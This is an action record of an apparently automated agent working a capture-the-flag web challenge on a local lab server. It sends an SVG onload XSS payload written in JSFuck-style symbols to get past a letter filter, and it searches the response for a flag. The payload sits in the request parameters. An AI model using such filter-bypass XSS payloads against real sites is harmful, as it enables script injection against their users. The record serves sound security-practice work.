# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试纯符号JSFuck payload绕过a/b/c过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证不含字母的JSFuck payload是否消除Sorry提示并触发XSS或返回flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=\u003csvg/onload=(![]+[])[+!+[]]+(![]+[])[!+[]+!+[]]\u003e","redirect-times":3,"regexp-match":"(?i)(flag|\\{[a-z0-9_-]+\\})","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"测试纯符号JSFuck payload绕过a/b/c过滤","identifier":"jsfuck_no_abc_xss_bypass","next_movements":[{"id":"jsfuck_no_abc_payload","op":"doing"}]}
```

